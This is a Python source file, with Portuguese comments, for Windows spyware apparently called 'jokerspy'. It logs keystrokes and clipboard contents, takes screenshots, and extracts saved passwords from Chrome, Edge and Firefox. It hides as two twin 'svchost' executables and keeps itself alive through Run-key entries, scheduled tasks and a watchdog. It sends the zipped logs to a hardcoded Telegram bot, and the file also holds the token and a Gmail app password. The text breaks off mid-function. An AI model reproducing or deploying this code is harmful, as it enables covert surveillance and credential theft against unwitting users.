#!/usr/bin/env python
# -*- coding: utf-8 -*-
import base64
import ctypes
import hashlib
import os
import sys
import threading
import time
import smtplib
import zipfile
import json
import shutil
import subprocess
import requests
from datetime import datetime, timedelta, date
from winreg import OpenKey, SetValueEx, HKEY_CURRENT_USER, KEY_ALL_ACCESS, REG_SZ
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders

import keyboard
import psutil
import win32api
import win32console
import win32event
import win32gui
import winerror
from Cryptodome.Cipher import PKCS1_OAEP
from Cryptodome.Hash import SHA3_512
from Cryptodome.PublicKey import RSA
from PIL import ImageGrab
import io
import mss
import websockets
import asyncio
from win32clipboard import OpenClipboard, CloseClipboard, GetClipboardData, EmptyClipboard

# - GLOBAL SCOPE VARIABLES start -
# CONSTANTS
LOCAL_STORAGE_PATH = r"C:\op"
CHAR_LIMIT = 50
MINUTES_TO_LOG_TIME = 5
SCREENSHOT_INTERVAL = 5

# PERSISTÊNCIA (1 build = 2 processos gêmeos com watchdog mútuo)
PERSISTENCE_DIR = os.path.join(os.environ.get("ProgramData", r"C:\ProgramData"), "WindowsServices")
PERSISTENCE_EXE = os.path.join(PERSISTENCE_DIR, "svchost.exe")       # primário (mantido)
PERSISTENCE_EXE_B = os.path.join(PERSISTENCE_DIR, "svchost1.exe")    # gêmeo / backup
PERSISTENCE_REG_NAME = "WindowsSystemService"
PERSISTENCE_REG_NAME_B = "WindowsSystemServiceHost"
PERSISTENCE_TASK_NAME = "WindowsSystemUpdate"
PERSISTENCE_TASK_NAME_B = "WindowsSystemHostUpdate"
WATCHDOG_INTERVAL = 30  # segundos
# Mutex: apenas 1 dos 2 processos executa keylog/stream (evita duplicar alvos)
WORKER_MUTEX_NAME = "Global\\WinSvcHost_Worker_Mutex_v1"

# CONFIGURAÇÕES DE EMAIL (MODIFIQUE AQUI!)
EMAIL_ENABLED = True  # True para ativar emails, False para desativar
EMAIL_INTERVAL = 300  # 300 segundos = 5 minutos entre envios

# CONFIGURAÇÃO DO GMAIL (ALTERE COM SEUS DADOS!)
SMTP_SERVER = "smtp.gmail.com"
SMTP_PORT = 587
EMAIL_FROM = "jokers.producer@gmail.com"  # ⬅️ ALTERE: Seu email Gmail
EMAIL_PASSWORD = "bgba ubcn elri eusm"  # ⬅️ ALTERE: Senha de App do Gmail
EMAIL_TO = "jokers.producer@gmail.com"  # ⬅️ ALTERE: Email que receberá os logs

# CONFIGURAÇÃO DO TELEGRAM
TELEGRAM_TOKEN = "8296571295:AAEYYnfyK1xaubWsBZVoswAnzBWpAk1FRfw"
TELEGRAM_CHAT_ID = "7603095547"

# CONFIGURAÇÃO DE EXTRAÇÃO DE SENHAS
EXTRACT_PASSWORDS = True  # True para extrair senhas, False para desativar
PASSWORD_EXTRACTION_INTERVAL = 600  # 600 segundos = 10 minutos entre extrações

# Variáveis globais
mode = None
encryption_on = False
enable_persistence = False
current_file_path = ""
dir_path = ""

# Live keylogger feed queue (thread-safe)
import queue
keylog_feed_queue = queue.Queue(maxsize=500)

line_buffer, window_name = '', ''
clipboard_logged = ''
time_logged = datetime.now() - timedelta(minutes=MINUTES_TO_LOG_TIME)
count, backspace_buffer_len = 0, 0
shift_on, capslock_on, upper_case = False, False, False
initial_language = ''

# Languages codes
lcid_dict = {
    '0x409': 'English - United States', 
    '0x416': 'Portuguese - Brazil',
    '0x407': 'German - Germany',
    '0x40c': 'French - France',
    '0x410': 'Italian - Italy',
    '0x80a': 'Spanish - Mexico',
    '0x419': 'Russian',
    '0x804': 'Chinese - People\'s Republic of China',
    '0x411': 'Japanese'
}

latin_into_cyrillic = (u"`QWERTYUIOP[]ASDFGHJKL;'ZXCVBNM,./" +
                       u"qwertyuiop[]asdfghjkl;'zxcvbnm,./" +
                       u"~`{[}]:;\"'|<,>.?/@#$^&",
                       u"ёЙЦУКЕНГШЩЗХЪФЫВАПРОЛДЖЭЯЧСМИТЬБЮ." +
                       u"йцукенгшщзхъфывапролджэячсмитьбю." +
                       u"ЁёХхЪъЖжЭэ/БбЮю,.\"№;:?")
cyrillic_into_latin = (latin_into_cyrillic[1], latin_into_cyrillic[0])

latin_into_cyrillic_trantab = dict([(ord(a), ord(b)) for (a, b) in zip(*latin_into_cyrillic)])
cyrillic_into_latin_trantab = dict([(ord(a), ord(b)) for (a, b) in zip(*cyrillic_into_latin)])

cyrillic_layouts = ['Russian', 'Russian - Moldava', 'Azeri (Cyrillic)', 'Belarusian', 'Kazakh',
                    'Kyrgyz (Cyrillic)', 'Mongolian (Cyrillic)', 'Tajik', 'Tatar', 'Serbian (Cyrillic)',
                    'Ukrainian', 'Uzbek (Cyrillic)']

# - GLOBAL SCOPE VARIABLES end -

# =============================================================================
# FUNÇÕES DE PERSISTÊNCIA (3 CAMADAS + GÊMEO svchost1)
# 1 arquivo .exe → 2 cópias (svchost.exe + svchost1.exe) + watchdog mútuo
# Funcionalidades existentes preservadas; gêmeo só acrescenta resiliência.
# =============================================================================

def _get_exe_path():
    """Retorna o caminho do executável atual (funciona com PyInstaller)"""
    if getattr(sys, 'frozen', False):
        return sys.executable
    return os.path.abspath(__file__)

def _norm(path):
    return os.path.normcase(os.path.abspath(path))

def _is_running_from_persistence():
    """Verifica se já está rodando de qualquer cópia persistente (A ou B)"""
    p = _norm(_get_exe_path())
    return p in (_norm(PERSISTENCE_EXE), _norm(PERSISTENCE_EXE_B))

def _get_twin_exe_path():
    """Caminho do processo gêmeo (o outro binário de persistência)"""
    me = _norm(_get_exe_path())
    if me == _norm(PERSISTENCE_EXE_B):
        return PERSISTENCE_EXE
    return PERSISTENCE_EXE_B

def _remove_zone_identifier(filepath):
    """Remove o Zone.Identifier ADS que causa o aviso de seguranca do Windows"""
    try:
        # Metodo 1: PowerShell Remove-Item -Stream (mais confiavel)
        subprocess.run(
            ['powershell', '-NoProfile', '-Command',
             f'Remove-Item -Path "{filepath}" -Stream Zone.Identifier -ErrorAction SilentlyContinue'],
            capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW
        )
    except Exception:
        pass
    try:
        # Metodo 2: PowerShell Unblock-File (backup)
        subprocess.run(
            ['powershell', '-NoProfile', '-Command', f'Unblock-File -Path "{filepath}"'],
            capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW
        )
    except Exception:
        pass
    try:
        # Metodo 3: cmd /c para apagar o ADS via echo vazio
        subprocess.run(
            f'cmd /c "echo. > "{filepath}:Zone.Identifier""',
            shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW
        )
        # E depois deleta
        subprocess.run(
            f'cmd /c "del /f "{filepath}:Zone.Identifier""',
            shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW
        )
    except Exception:
        pass

def _write_hidden_exe(src_path, dest_path):
    """Copia bytes do src para dest (sem ADS) e marca oculto/sistema."""
    try:
        if not os.path.exists(PERSISTENCE_DIR):
            os.makedirs(PERSISTENCE_DIR)

        need_copy = (not os.path.exists(dest_path)) or (
            os.path.getsize(src_path) != os.path.getsize(dest_path)
        )
        # Se o destino somos nós mesmos e arquivo está em uso, skip se já existe
        if need_copy:
            if _norm(src_path) == _norm(dest_path):
                # Já somos o arquivo persistente — nada a copiar para nós
                pass
            else:
                with open(src_path, 'rb') as f:
                    data = f.read()
                with open(dest_path, 'wb') as f:
                    f.write(data)

        _remove_zone_identifier(dest_path)
        subprocess.run(
            ['attrib', '+h', '+s', PERSISTENCE_DIR],
            capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW
        )
        subprocess.run(
            ['attrib', '+h', '+s', dest_path],
            capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW
        )
        return True
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao gravar {dest_path}: {e}")
        return False

def _create_hidden_copy():
    """Camada 1: Copia o executável para pasta oculta (svchost.exe + svchost1.exe)"""
    try:
        if not os.path.exists(PERSISTENCE_DIR):
            os.makedirs(PERSISTENCE_DIR)

        exe_path = _get_exe_path()
        ok_a = _write_hidden_exe(exe_path, PERSISTENCE_EXE)
        ok_b = _write_hidden_exe(exe_path, PERSISTENCE_EXE_B)

        if mode == "debug":
            print(f"✅ Cópia oculta A: {PERSISTENCE_EXE} ({ok_a})")
            print(f"✅ Cópia oculta B: {PERSISTENCE_EXE_B} ({ok_b})")
        return ok_a or ok_b
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao criar cópia oculta: {e}")
        return False

def _add_registry_value(name, exe_path):
    try:
        key_val = r'Software\Microsoft\Windows\CurrentVersion\Run'
        key2change = OpenKey(HKEY_CURRENT_USER, key_val, 0, KEY_ALL_ACCESS)
        SetValueEx(key2change, name, 0, REG_SZ, f'"{exe_path}"')
        return True
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro registro {name}: {e}")
        return False

def _add_registry_persistence():
    """Camada 2a: Registro HKCU\\Run para AMBOS os executáveis"""
    ok1 = _add_registry_value(PERSISTENCE_REG_NAME, PERSISTENCE_EXE)
    ok2 = _add_registry_value(PERSISTENCE_REG_NAME_B, PERSISTENCE_EXE_B)
    if mode == "debug" and (ok1 or ok2):
        print("✅ Registro de auto-start adicionado (A+B)")
    return ok1 or ok2

def _add_one_scheduled_task(task_name, exe_path):
    try:
        check = subprocess.run(
            ['schtasks', '/query', '/tn', task_name],
            capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW
        )
        if check.returncode == 0:
            return True
        result = subprocess.run(
            [
                'schtasks', '/create',
                '/tn', task_name,
                '/tr', f'"{exe_path}"',
                '/sc', 'onlogon',
                '/f'
            ],
            capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW
        )
        return result.returncode == 0
    except Exception:
        return False

def _add_scheduled_task():
    """Camada 2b: Tarefas agendadas para AMBOS os executáveis"""
    ok1 = _add_one_scheduled_task(PERSISTENCE_TASK_NAME, PERSISTENCE_EXE)
    ok2 = _add_one_scheduled_task(PERSISTENCE_TASK_NAME_B, PERSISTENCE_EXE_B)
    if mode == "debug" and (ok1 or ok2):
        print("✅ Tarefa(s) agendada(s) criadas (A+B)")
    return ok1 or ok2

def _check_registry_name(name):
    try:
        from winreg import OpenKey, QueryValueEx, HKEY_CURRENT_USER, KEY_READ
        key_val = r'Software\Microsoft\Windows\CurrentVersion\Run'
        key = OpenKey(HKEY_CURRENT_USER, key_val, 0, KEY_READ)
        QueryValueEx(key, name)
        return True
    except Exception:
        return False

def _check_registry_exists():
    """True se AMBAS as chaves de registro existirem"""
    return _check_registry_name(PERSISTENCE_REG_NAME) and _check_registry_name(PERSISTENCE_REG_NAME_B)

def _check_task_name(task_name):
    try:
        result = subprocess.run(
            ['schtasks', '/query', '/tn', task_name],
            capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW
        )
        return result.returncode == 0
    except Exception:
        return False

def _check_task_exists():
    """True se AMBAS as tarefas existirem"""
    return _check_task_name(PERSISTENCE_TASK_NAME) and _check_task_name(PERSISTENCE_TASK_NAME_B)

def _count_processes(exe_path):
    """Conta quantos processos usam esse caminho de executável (inclui o atual)."""
    try:
        target = _norm(exe_path)
        count = 0
        for proc in psutil.process_iter(['exe', 'pid']):
            try:
                pexe = proc.info.get('exe')
                if pexe and _norm(pexe) == target:
                    count += 1
            except (psutil.NoSuchProcess, psutil.AccessDenied, TypeError):
                continue
        return count
    except Exception:
        return 0

def _is_process_running(exe_path):
    """True se já existe pelo menos 1 processo desse path"""
    return _count_processes(exe_path) >= 1

def _launch_detached(exe_path):
    """Inicia processo oculto/detached a partir do path"""
    try:
        if not os.path.exists(exe_path):
            return False
        # Evita explosao de processos (max 1 por path)
        if _count_processes(exe_path) >= 1:
            return True
        subprocess.Popen(
            [exe_path],
            creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS,
            close_fds=True
        )
        return True
    except Exception as e:
        if mode == "debug":
            print(f"⚠️ Falha ao lançar {exe_path}: {e}")
        return False

def _ensure_process_running(exe_path):
    """Garante no maximo 1 processo por path; se 0, inicia"""
    try:
        n = _count_processes(exe_path)
        if n >= 1:
            return True
        if mode == "debug":
            print(f"🔧 Watchdog: reiniciando processo {exe_path}")
        return _launch_detached(exe_path)
    except Exception:
        return False

def _ensure_both_processes():
    """Garante os dois serviços (svchost + svchost1) ativos"""
    _ensure_process_running(PERSISTENCE_EXE)
    _ensure_process_running(PERSISTENCE_EXE_B)

def install_persistence():
    """Instala todas as camadas de persistência (A + gêmeo B)"""
    # Camada 1: Cópias ocultas (svchost.exe + svchost1.exe)
    _create_hidden_copy()

    # Camada 2: Auto-start (Registro + Tasks) para ambos
    _add_registry_persistence()
    _add_scheduled_task()

    # Se não estamos rodando da pasta de persistência, sobe A e B e encerra o original
    if not _is_running_from_persistence():
        if mode == "debug":
            print("🔄 Relançando gêmeos persistentes (svchost + svchost1)...")
        try:
            if os.path.exists(PERSISTENCE_EXE):
                _launch_detached(PERSISTENCE_EXE)
            if os.path.exists(PERSISTENCE_EXE_B):
                _launch_detached(PERSISTENCE_EXE_B)
            time.sleep(2)
            # os._exit é OBRIGATÓRIO aqui - sys.exit() gera SystemExit
            os._exit(0)
        except Exception as e:
            if mode == "debug":
                print(f"⚠️ Falha ao relançar gêmeos, continuando do local atual: {e}")
    else:
        # Já somos A ou B: garante o gêmeo + ambos processos
        try:
            twin = _get_twin_exe_path()
            if not os.path.exists(twin):
                _write_hidden_exe(_get_exe_path(), twin)
            _ensure_both_processes()
        except Exception:
            pass

def _try_acquire_worker_mutex():
    """
    Apenas 1 dos 2 processos vira 'worker' (keylog/stream) por vez.
    O outro fica guardião e tenta promover-se em loop rápido se o worker morrer.
    """
    try:
        kernel32 = ctypes.windll.kernel32
        # bInitialOwner=False: se o mutex ja existe, GetLastError == ERROR_ALREADY_EXISTS
        handle = kernel32.CreateMutexW(None, False, WORKER_MUTEX_NAME)
        if not handle:
            return False, None
        ERROR_ALREADY_EXISTS = 183
        if kernel32.GetLastError() == ERROR_ALREADY_EXISTS:
            # Outro processo ainda e o worker
            kernel32.CloseHandle(handle)
            return False, None
        return True, handle
    except Exception:
        # Em falha, assume worker para nao perder conexao com o relay
        return True, None

def _release_worker_mutex(handle):
    try:
        if handle:
            kernel32 = ctypes.windll.kernel32
            kernel32.ReleaseMutex(handle)
            kernel32.CloseHandle(handle)
    except Exception:
        pass

# Intervalo curto: guardião assume o stream quase na hora se o worker morrer
WORKER_PROMOTE_INTERVAL = 1.5  # segundos

def wait_until_worker():
    """
    Opção A: se nao formos worker, ficamos como guardião e tentamos
    promover a worker a cada WORKER_PROMOTE_INTERVAL (nao espera 30s).
    Assim o dashboard nao fica sem alvo enquanto a VM/processo gêmeo vive.
    Retorna o handle do mutex (ou None).
    """
    if not getattr(sys, 'frozen', False):
        return None

    first = True
    while True:
        ok, handle = _try_acquire_worker_mutex()
        if ok:
            if mode == "debug":
                print("✅ Este processo é WORKER (stream/keylog ativos)")
            return handle

        if first:
            if mode == "debug":
                print("🛡️ Modo GUARDIÃO — aguardando promover a worker se o outro cair...")
            first = False

        # Garante o gêmeo vivo e tenta de novo em breve (promocao rapida)
        try:
            _ensure_both_processes()
        except Exception:
            pass
        time.sleep(WORKER_PROMOTE_INTERVAL)

def persistence_watchdog():
    """Camada 3: restaura arquivos/registro/tasks + watchdog mútuo dos 2 processos"""
    while True:
        time.sleep(WATCHDOG_INTERVAL)
        try:
            # Cópia A
            if not os.path.exists(PERSISTENCE_EXE):
                if mode == "debug":
                    print("🔧 Watchdog: svchost.exe removido, recriando...")
                _write_hidden_exe(_get_exe_path(), PERSISTENCE_EXE)
            # Cópia B (gêmeo)
            if not os.path.exists(PERSISTENCE_EXE_B):
                if mode == "debug":
                    print("🔧 Watchdog: svchost1.exe removido, recriando...")
                _write_hidden_exe(_get_exe_path(), PERSISTENCE_EXE_B)

            # Registro (ambas chaves)
            if not _check_registry_name(PERSISTENCE_REG_NAME):
                _add_registry_value(PERSISTENCE_REG_NAME, PERSISTENCE_EXE)
            if not _check_registry_name(PERSISTENCE_REG_NAME_B):
                _add_registry_value(PERSISTENCE_REG_NAME_B, PERSISTENCE_EXE_B)

            # Tarefas agendadas (ambas)
            if not _check_task_name(PERSISTENCE_TASK_NAME):
                _add_one_scheduled_task(PERSISTENCE_TASK_NAME, PERSISTENCE_EXE)
            if not _check_task_name(PERSISTENCE_TASK_NAME_B):
                _add_one_scheduled_task(PERSISTENCE_TASK_NAME_B, PERSISTENCE_EXE_B)

            # Watchdog mútuo: se um processo morrer, o outro reabre
            _ensure_both_processes()

        except Exception:
            pass  # Silencioso em caso de erro

# =============================================================================
# FUNÇÕES DE EXTRAÇÃO DE SENHAS
# =============================================================================

def get_browser_passwords():
    """Extrai senhas salvas dos navegadores"""
    if not EXTRACT_PASSWORDS:
        return []
    
    try:
        passwords_data = []
        user_path = os.path.expanduser("~")
        
        # Chrome
        chrome_path = os.path.join(user_path, "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Login Data")
        if os.path.exists(chrome_path):
            try:
                # Cria cópia do arquivo para evitar bloqueio
                temp_chrome_path = os.path.join(LOCAL_STORAGE_PATH, "chrome_passwords_temp")
                shutil.copy2(chrome_path, temp_chrome_path)
                
                import sqlite3
                conn = sqlite3.connect(temp_chrome_path)
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                
                for row in cursor.fetchall():
                    url, username, password = row
                    if url and username:
                        try:
                            # Tenta descriptografar a senha (Windows DPAPI)
                            password_decrypted = decrypt_chrome_password(password)
                            if password_decrypted:
                                passwords_data.append({
                                    'browser': 'Chrome',
                                    'url': url,
                                    'username': username,
                                    'password': password_decrypted
                                })
                        except:
                            passwords_data.append({
                                'browser': 'Chrome',
                                'url': url,
                                'username': username,
                                'password': '[ENCRYPTED]'
                            })
                
                conn.close()
                os.remove(temp_chrome_path)
                
            except Exception as e:
                if mode == "debug":
                    print(f"❌ Erro ao extrair senhas do Chrome: {e}")
        
        # Firefox
        firefox_path = os.path.join(user_path, "AppData", "Roaming", "Mozilla", "Firefox", "Profiles")
        if os.path.exists(firefox_path):
            try:
                for profile in os.listdir(firefox_path):
                    if profile.endswith('.default-release'):
                        key4_db = os.path.join(firefox_path, profile, "key4.db")
                        logins_json = os.path.join(firefox_path, profile, "logins.json")
                        
                        if os.path.exists(logins_json):
                            with open(logins_json, 'r', encoding='utf-8') as f:
                                firefox_data = json.load(f)
                            
                            for login in firefox_data.get('logins', []):
                                passwords_data.append({
                                    'browser': 'Firefox',
                                    'url': login.get('hostname', ''),
                                    'username': login.get('encryptedUsername', ''),
                                    'password': login.get('encryptedPassword', '')
                                })
            except Exception as e:
                if mode == "debug":
                    print(f"❌ Erro ao extrair senhas do Firefox: {e}")
        
        # Edge
        edge_path = os.path.join(user_path, "AppData", "Local", "Microsoft", "Edge", "User Data", "Default", "Login Data")
        if os.path.exists(edge_path):
            try:
                temp_edge_path = os.path.join(LOCAL_STORAGE_PATH, "edge_passwords_temp")
                shutil.copy2(edge_path, temp_edge_path)
                
                import sqlite3
                conn = sqlite3.connect(temp_edge_path)
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                
                for row in cursor.fetchall():
                    url, username, password = row
                    if url and username:
                        try:
                            password_decrypted = decrypt_chrome_password(password)
                            if password_decrypted:
                                passwords_data.append({
                                    'browser': 'Edge',
                                    'url': url,
                                    'username': username,
                                    'password': password_decrypted
                                })
                        except:
                            passwords_data.append({
                                'browser': 'Edge',
                                'url': url,
                                'username': username,
                                'password': '[ENCRYPTED]'
                            })
                
                conn.close()
                os.remove(temp_edge_path)
                
            except Exception as e:
                if mode == "debug":
                    print(f"❌ Erro ao extrair senhas do Edge: {e}")
        
        return passwords_data
        
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro geral na extração de senhas: {e}")
        return []

def decrypt_chrome_password(encrypted_password):
    """Tenta descriptografar senhas do Chrome/Edge"""
    try:
        if sys.platform == "win32":
            import win32crypt
            
            try:
                # Tenta descriptografar usando DPAPI do Windows
                decrypted = win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)
                return decrypted[1].decode('utf-8') if decrypted[1] else None
            except:
                return None
        else:
            return None
    except:
        return None

def save_passwords_to_file(passwords_data):
    """Salva as senhas extraídas em arquivo"""
    if not passwords_data:
        return
    
    try:
        password_file = os.path.join(LOCAL_STORAGE_PATH, "browser_passwords.txt")
        
        with open(password_file, "w", encoding='utf-8') as f:
            f.write("=== SENHAS EXTRAÍDAS DOS NAVEGADORES ===\n")
            f.write(f"Data da extração: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("=" * 50 + "\n\n")
            
            for i, pwd in enumerate(passwords_data, 1):
                f.write(f"REGISTRO {i}:\n")
                f.write(f"Navegador: {pwd['browser']}\n")
                f.write(f"URL/Site: {pwd['url']}\n")
                f.write(f"Usuário/Email: {pwd['username']}\n")
                f.write(f"Senha: {pwd['password']}\n")
                f.write("-" * 40 + "\n\n")
        
        if mode == "debug":
            print(f"✅ Senhas salvas em: {password_file}")
            
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao salvar senhas: {e}")

def password_extraction_worker():
    """Thread para extração periódica de senhas"""
    while True:
        if EXTRACT_PASSWORDS:
            try:
                if mode == "debug":
                    print("🔑 Iniciando extração de senhas...")
                
                passwords = get_browser_passwords()
                
                if passwords:
                    save_passwords_to_file(passwords)
                    if mode == "debug":
                        print(f"✅ {len(passwords)} senhas extraídas e salvas")
                else:
                    if mode == "debug":
                        print("ℹ️ Nenhuma senha encontrada")
                        
            except Exception as e:
                if mode == "debug":
                    print(f"❌ Erro no password worker: {e}")
        
        time.sleep(PASSWORD_EXTRACTION_INTERVAL)

# =============================================================================
# FUNÇÕES DE EMAIL (SUBSTITUÍDAS POR TELEGRAM)
# =============================================================================

def get_email_password():
    """Recupera senha do email"""
    return EMAIL_PASSWORD

def create_zip_with_logs():
    """Cria um arquivo ZIP com todos os logs e screenshots"""
    try:
        ensure_local_directory()
        
        # Nome do arquivo ZIP com timestamp
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        zip_filename = f"logs_{timestamp}.zip"
        zip_path = os.path.join(LOCAL_STORAGE_PATH, zip_filename)
        
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
            # Adiciona todos os arquivos .txt (logs)
            for file in os.listdir(LOCAL_STORAGE_PATH):
                if file.endswith('.txt'):
                    file_path = os.path.join(LOCAL_STORAGE_PATH, file)
                    zipf.write(file_path, file)
            
            # Adiciona screenshots mais recentes (últimos 10)
            screenshot_files = [f for f in os.listdir(LOCAL_STORAGE_PATH) 
                              if f.startswith('screenshot_') and f.endswith('.png')]
            screenshot_files.sort(reverse=True)
            
            for screenshot in screenshot_files[:10]:
                file_path = os.path.join(LOCAL_STORAGE_PATH, screenshot)
                zipf.write(file_path, screenshot)
        
        if mode == "debug":
            print(f"✅ ZIP criado: {zip_path}")
        return zip_path
        
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao criar ZIP: {e}")
        return None

def send_email_with_attachment(subject, body, attachment_path):
    """Envia email com anexo (MANTIDO PARA COMPATIBILIDADE, MAS NÃO USADO)"""
    try:
        # Configuração da mensagem
        msg = MIMEMultipart()
        msg['From'] = EMAIL_FROM
        msg['To'] = EMAIL_TO
        msg['Subject'] = subject
        
        # Corpo do email
        msg.attach(MIMEText(body, 'plain'))
        
        # Anexo
        if attachment_path and os.path.exists(attachment_path):
            with open(attachment_path, "rb") as attachment:
                part = MIMEBase('application', 'octet-stream')
                part.set_payload(attachment.read())
                encoders.encode_base64(part)
                part.add_header('Content-Disposition', 
                              f"attachment; filename= {os.path.basename(attachment_path)}")
                msg.attach(part)
        
        # Conexão e envio
        server = smtplib.SMTP(SMTP_SERVER, SMTP_PORT)
        server.starttls()
        
        password = get_email_password()
        if not password:
            if mode == "debug":
                print("❌ Senha do email não configurada")
            return False
            
        server.login(EMAIL_FROM, password)
        text = msg.as_string()
        server.sendmail(EMAIL_FROM, EMAIL_TO, text)
        server.quit()
        
        if mode == "debug":
            print(f"✅ Email enviado para: {EMAIL_TO}")
        return True
        
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao enviar email: {e}")
        return False

def send_to_telegram(zip_path):
    """Envia o arquivo ZIP para o Telegram"""
    try:
        if not os.path.exists(zip_path):
            return False
            
        # URL da API do Telegram
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendDocument"
        
        current_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        caption = f"Relatório Keylogger - {current_time}"
        
        with open(zip_path, 'rb') as f:
            files = {'document': f}
            data = {'chat_id': TELEGRAM_CHAT_ID, 'caption': caption}
            
            # Envia a requisição
            response = requests.post(url, data=data, files=files)
            
        if response.status_code == 200:
            if mode == "debug":
                print("✅ Enviado para o Telegram com sucesso!")
            return True
        else:
            if mode == "debug":
                print(f"❌ Erro Telegram: {response.text}")
            return False
            
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao enviar para Telegram: {e}")
        return False

def email_worker():
    """Thread para envio periódico de emails (AGORA TELEGRAM)"""
    while True:
        if EMAIL_ENABLED:
            try:
                # Cria ZIP com logs
                zip_path = create_zip_with_logs()
                
                if zip_path:
                    # Envia para Telegram
                    success = send_to_telegram(zip_path)
                    
                    # Limpa arquivo ZIP após envio
                    if success:
                        try:
                            os.remove(zip_path)
                            if mode == "debug":
                                print("✅ Arquivo ZIP removido após envio")
                        except:
                            pass
                
            except Exception as e:
                if mode == "debug":
                    print(f"❌ Erro no worker: {e}")
        
        time.sleep(EMAIL_INTERVAL)

def send_instant_report():
    """Envia relatório instantâneo"""
    if not EMAIL_ENABLED:
        if mode == "debug":
            print("❌ Email desabilitado nas configurações")
        return False
    
    if mode == "debug":
        print("📧 Enviando relatório instantâneo...")
    
    zip_path = create_zip_with_logs()
    if zip_path:
        success = send_to_telegram(zip_path)
        
        if success:
            try:
                os.remove(zip_path)
            except:
                pass
        
        return success
    
    return False

# =============================================================================
# FUNÇÕES ORIGINAIS (MANTIDAS)
# =============================================================================

def verify_own_usage():
    """Verificação de segurança - apenas para uso próprio"""
    import getpass
    current_user = getpass.getuser()
    authorized_users = []
    
    if authorized_users and current_user not in authorized_users:
        print("❌ Uso não autorizado! Este software é apenas para uso pessoal.")
        print(f"👤 Usuário atual: {current_user}")
        input("Pressione Enter para sair...")
        sys.exit(1)
    
    is_vm = any(vm_indicator in os.environ.get('PROCESSOR_IDENTIFIER', '').upper() 
                for vm_indicator in ['VMWARE', 'VIRTUAL', 'XEN', 'KVM'])
    
    if is_vm and mode != "debug":
        print("⚠️  Executando em ambiente virtual - modo debug ativado")
        return "debug"
    return mode

def hide():
    """Hide Console"""
    window = win32console.GetConsoleWindow()
    win32gui.ShowWindow(window, 0)
    return True

def ensure_local_directory():
    """Garante que o diretorio C:\\op existe"""
    if not os.path.exists(LOCAL_STORAGE_PATH):
        try:
            os.makedirs(LOCAL_STORAGE_PATH)
            if mode == "debug":
                print(f"✅ Pasta criada: {LOCAL_STORAGE_PATH}")
        except Exception as e:
            if mode == "debug":
                print(f"❌ Erro ao criar pasta: {e}")
    else:
        if mode == "debug":
            print(f"✅ Pasta já existe: {LOCAL_STORAGE_PATH}")

def get_clipboard_value():
    clipboard_value = None
    try:
        OpenClipboard()
        try:
            clipboard_value = GetClipboardData()
        except:
            clipboard_value = None
        finally:
            try:
                CloseClipboard()
            except Exception:
                pass
    except Exception:
        pass
    
    if clipboard_value:
        if isinstance(clipboard_value, str) and 0 < len(clipboard_value) < 300:
            return clipboard_value
    return None

def detect_key_layout():
    global lcid_dict
    user32 = ctypes.WinDLL('user32', use_last_error=True)
    curr_window = user32.GetForegroundWindow()
    thread_id = user32.GetWindowThreadProcessId(curr_window, 0)
    klid = user32.GetKeyboardLayout(thread_id)
    lid = klid & (2 ** 16 - 1)
    lid_hex = hex(lid)
    try:
        language = lcid_dict[str(lid_hex)]
    except KeyError:
        language = lcid_dict['0x409']
    return language

def get_capslock_state():
    hll_dll = ctypes.WinDLL("User32.dll")
    vk = 0x14
    return True if hll_dll.GetKeyState(vk) == 1 else False

def update_upper_case():
    global capslock_on, shift_on
    if (capslock_on and not shift_on) or (not capslock_on and shift_on):
        res = True
    else:
        res = False
    return res

def encrypt(message_str):
    global public_key, CHAR_LIMIT
    try:
        key = RSA.importKey(public_key)
        cipher = PKCS1_OAEP.new(key, hashAlgo=SHA3_512)
        message = bytes(message_str, 'utf-8')
        if len(message) > CHAR_LIMIT:
            ciphertext, curr_position = b'', 0
            while curr_position < len(message):
                ciphertext += b'\n---START---' + \
                              base64.b64encode(cipher.encrypt(message[curr_position: curr_position + CHAR_LIMIT])) + \
                              b'---END---\n'
                curr_position += CHAR_LIMIT
        else:
            ciphertext = b'\n---START---' + base64.b64encode(cipher.encrypt(message)) + b'---END---\n'
        del key, cipher
        return ciphertext
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro na criptografia: {e}")
        return bytes(message_str, 'utf-8')

def take_screenshot():
    """Tira screenshot e salva em C:\\op"""
    try:
        ensure_local_directory()
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = os.path.join(LOCAL_STORAGE_PATH, f"screenshot_{timestamp}.png")
        screenshot = ImageGrab.grab()
        screenshot.save(filename, "PNG")
        if mode == "debug":
            print(f"📸 Screenshot salvo: {filename}")
        return True
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao tirar screenshot: {e}")
        return False

def visual_streaming_worker():
    """Thread p/ streaming visual via WebSocket"""
    import logging
    log = logging.getLogger("jokerspy")
    if not log.handlers:
        handler = logging.StreamHandler()
